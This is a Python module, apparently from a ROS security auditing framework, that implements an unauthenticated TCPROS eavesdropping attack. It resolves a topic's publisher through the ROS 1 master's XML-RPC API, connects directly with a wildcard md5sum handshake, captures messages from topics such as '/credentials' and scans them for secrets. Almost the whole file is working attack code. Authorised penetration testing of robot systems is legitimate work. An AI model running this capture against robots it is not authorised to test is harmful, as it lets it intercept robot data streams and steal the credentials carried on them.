"""Capture TCPROS traffic without requiring the `rostopic` binary.

Implement TCPROS directly with Python sockets to connect to a ROS 1 publisher
and read its message stream. The transport protocol has no authentication, so
any TCP client can connect and read messages without installing ROS.

Flow:
  1. Query the rosmaster XML-RPC API: lookupNode → lookupPublisher → node URI.
  2. Query the publisher XML-RPC API: requestTopic → host:port TCPROS.
  3. Open a TCP connection and send the TCPROS handshake header.
  4. Read and decode TCPROS messages (4-byte length + data)."""
from __future__ import annotations

import json
import socket
import struct
import time

from rosario_contracts import (
    xmlrpc_proxy,
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    scan_text_secrets,
)

CALLER_ID = "/rosario_capture"


def _encode_tcpros_header(fields: dict[str, str]) -> bytes:
    """Serialize a field dictionary in TCPROS header format."""
    encoded_fields = []
    for key, value in fields.items():
        field = f"{key}={value}".encode("utf-8")
        encoded_fields.append(struct.pack("<I", len(field)) + field)
    header_data = b"".join(encoded_fields)
    return struct.pack("<I", len(header_data)) + header_data


def _recv_exact(sock: socket.socket, n: int, timeout: float = 5.0) -> bytes:
    """Read exactly n bytes from the socket."""
    data = b""
    deadline = time.time() + timeout
    while len(data) < n:
        remaining = deadline - time.time()
        if remaining <= 0:
            raise TimeoutError(f"Timeout reading {n} bytes (received {len(data)})")
        sock.settimeout(remaining)
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError("Connection closed by publisher")
        data += chunk
    return data


def _decode_tcpros_header(data: bytes) -> dict[str, str]:
    """Decode the TCPROS publisher response header."""
    fields: dict[str, str] = {}
    offset = 0
    while offset < len(data):
        if offset + 4 > len(data):
            break
        field_len = struct.unpack_from("<I", data, offset)[0]
        offset += 4
        if offset + field_len > len(data):
            break
        field_bytes = data[offset:offset + field_len]
        offset += field_len
        try:
            field_str = field_bytes.decode("utf-8", errors="replace")
            if "=" in field_str:
                k, v = field_str.split("=", 1)
                fields[k] = v
        except Exception:
            pass
    return fields


def _try_decode_string_message(payload: bytes) -> str:
    """Try to decode the payload as std_msgs/String (4-byte length + UTF-8 string)."""
    try:
        if len(payload) >= 4:
            str_len = struct.unpack_from("<I", payload, 0)[0]
            if 4 + str_len <= len(payload):
                return payload[4:4 + str_len].decode("utf-8", errors="replace")
    except Exception:
        pass
    # Fallback: decode as raw UTF-8
    try:
        return payload.decode("utf-8", errors="replace")
    except Exception:
        return repr(payload[:100])


class ROS1TrafficCaptureModule(AttackModule):
    MODULE_NAME = "ros1_traffic_capture"
    ROS_VERSION = "1"
    PHASE = "recon"
    DEFAULT_DURATION = 30
    DESCRIPTION = (
        "Capture TCPROS traffic without using the rostopic binary. "
        "Implements the ROS 1 protocol directly with Python sockets. "
        "TCPROS transport has no authentication: any TCP client can read the stream."
    )
    REQUIRED_PARAMS = ["topic"]
    OPTIONAL_PARAMS = ["message_type", "duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic' (e.g. /credentials, /chatter)")
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        topic = params.topic
        master_uri = params.master_uri or f"http://{params.target_ip}:11311"
        msg_type = params.message_type or "*"

        self.log.info(
            f"Direct TCPROS capture on '{topic}' without rostopic (master: {master_uri})"
        )

        master = xmlrpc_proxy(master_uri)

        # Step 1: Resolve the topic publisher
        try:
            code, msg_txt, state = master.getSystemState(CALLER_ID)
        except Exception as e:
            raise ConnectionError(f"Could not connect to rosmaster: {e}")

        publishers_state, _, _ = state

        pub_map: dict[str, list[str]] = {}
        for topic_name, nodes in publishers_state:
            pub_map[topic_name] = nodes

        if topic not in pub_map or not pub_map[topic]:
            # Topic has no active publishers
            return AuditReportSchema(
                session_id=params.audit_session_id,
                module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary=f"No active publishers on '{topic}'",
                findings=[Finding(
                    title=f"No publishers on '{topic}'",
                    description=f"The rosmaster reports no active publisher for '{topic}'.",
                    evidence="",
                    severity=Severity.INFO,
                )],
                raw_output="{}",
                success=True,
            )

        publisher_node = pub_map[topic][0]
        self.log.info(f"Publisher found: {publisher_node}")

        # Step 2: lookupNode → node URI
        try:
            code2, _, node_uri = master.lookupNode(CALLER_ID, publisher_node)
            if code2 != 1:
                raise RuntimeError(f"lookupNode failed for {publisher_node}: {code2}")
        except Exception as e:
            raise ConnectionError(f"Could not get URI for node {publisher_node}: {e}")

        self.log.info(f"Publisher node URI: {node_uri}")

        # Step 3: requestTopic → TCPROS endpoint
        node_proxy = xmlrpc_proxy(node_uri)
        try:
            code3, _, protocols = node_proxy.requestTopic(
                CALLER_ID, topic, [["TCPROS"]]
            )
            if code3 != 1:
                raise RuntimeError(f"requestTopic failed: {code3}")
        except Exception as e:
            raise ConnectionError(f"Could not negotiate TCPROS with {node_uri}: {e}")

        if not protocols or protocols[0] != "TCPROS":
            raise RuntimeError(f"Unsupported protocol: {protocols}")

        _, tcpros_host, tcpros_port = protocols
        self.log.info(f"Endpoint TCPROS: {tcpros_host}:{tcpros_port}")

        # Step 4: Direct TCP connection and TCPROS handshake
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10.0)

        try:
            sock.connect((tcpros_host, int(tcpros_port)))
            self.log.success(f"TCP connection established with {tcpros_host}:{tcpros_port} — WITHOUT authentication")

            # Send TCPROS header (subscriber header)
            header = _encode_tcpros_header({
                "callerid": CALLER_ID,
                "topic": topic,
                "type": msg_type,
                "md5sum": "*",  # Wildcard — accepts any type
                "message_definition": "",
            })
            sock.sendall(header)

            # Read publisher response header
            resp_len_bytes = _recv_exact(sock, 4, timeout=5.0)
            resp_len = struct.unpack("<I", resp_len_bytes)[0]
            if resp_len > 0 and resp_len < 65536:
                resp_data = _recv_exact(sock, resp_len, timeout=5.0)
                resp_fields = _decode_tcpros_header(resp_data)
                self.log.info(f"TCPROS response header: type={resp_fields.get('type', '?')} "
                              f"md5={resp_fields.get('md5sum', '?')[:16]}...")
            else:
                resp_fields = {}

            # Step 5: Capture messages
            captured: list[dict] = []
            end_time = time.time() + params.duration_seconds
            sock.settimeout(1.0)

            while time.time() < end_time and len(captured) < 100:
                try:
                    # TCPROS message frame: 4-byte little-endian length + payload
                    len_bytes = _recv_exact(sock, 4, timeout=1.0)
                    msg_len = struct.unpack("<I", len_bytes)[0]
                    if msg_len == 0:
                        continue  # valid empty frame — stream remains aligned
                    if msg_len > 1_000_000:
                        # Misaligned stream: continuing would consume misaligned bytes
                        # as payload. Stop here — there is no reliable way
                        # to resynchronize TCPROS without reopening the connection.
                        self.log.warning(
                            f"TCPROS frame with abnormal length ({msg_len}B); stream misaligned; closing capture"
                        )
                        break
                    payload = _recv_exact(sock, msg_len, timeout=3.0)
                    text = _try_decode_string_message(payload)
                    captured.append({
                        "raw_len": msg_len,
                        "text": text[:500],
                        "hex_preview": payload[:32].hex(),
                    })
                    self.log.info(f"TCPROS message captured ({msg_len}B): {text[:120]}")
                except TimeoutError:
                    # No data available during the window — keep waiting
                    continue
                except (ConnectionError, OSError) as e:
                    self.log.warning(f"TCPROS connection closed: {e}")
                    break

        finally:
            sock.close()

        # Analyze for sensitive patterns
        findings: list[Finding] = []
        sensitive_hits: list[dict] = []
        all_text = " ".join(c["text"] for c in captured)

        for name, sev, unique in scan_text_secrets(all_text):
            sensitive_hits.append({"pattern": name, "matches": unique})
            findings.append(Finding(
                title=f"Sensitive data captured via TCPROS on '{topic}': {name}",
                description=(
                    f"Topic '{topic}' transmits sensitive data of type '{name}' without encryption. "
                    f"Captured directly via TCP socket (TCPROS protocol), without using "
                    f"ROS tools — any host with TCP access can read the stream."
                ),
                evidence=f"Examples: {unique}",
                severity=sev,
            ))

        # Always add a finding about the protocol exposure
        proto_finding = Finding(
            title=f"Unauthenticated TCPROS protocol: '{topic}'",
            description=(
                f"A direct TCPROS connection was established to publisher '{publisher_node}' "
                f"({tcpros_host}:{tcpros_port}) without presenting credentials. "
                f"Captured {len(captured)} messages using only standard Python sockets, "
                f"without installing ROS or using the `rostopic` binary."
            ),
            evidence=(
                f"Node: {publisher_node} | Endpoint: {tcpros_host}:{tcpros_port} | "
                f"Messages captured: {len(captured)}"
            ),
            severity=Severity.HIGH,
        )
        findings.insert(0, proto_finding)

        if not captured and len(findings) == 1:
            # Note: this TCPROS header always sends md5sum="*" (around line 201), regardless of
            # msg_type — the publisher cannot reject a type/MD5 mismatch here
            # (unlike ros1_topic_listen, which uses rospy.Subscriber with the actual type
            # and can therefore encounter a silent rejection due to differing distro MD5s).
            findings.append(Finding(
                title=f"No data received on '{topic}' for {params.duration_seconds}s",
                description=(
                    "The TCPROS connection was established (with wildcard md5sum '*', which the publisher did not "
                    "may reject a type mismatch) but no messages were received: the "
                    "topic probably has no data flowing at this time."
                ),
                evidence="",
                severity=Severity.INFO,
            ))

        sev_order = [Severity.INFO, Severity.LOW, Severity.MEDIUM, Severity.HIGH, Severity.CRITICAL]
        severity = max(findings, key=lambda f: sev_order.index(f.severity)).severity

        self.log.success(
            f"TCPROS capture complete: {len(captured)} messages on '{topic}' via direct socket"
        )

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=(
                f"Direct TCPROS capture on '{topic}': {len(captured)} messages captured without rostopic. "
                f"{len(sensitive_hits)} sensitive data types detected."
            ),
            findings=findings,
            raw_output=json.dumps(captured[:20], indent=2),
            success=True,
        )
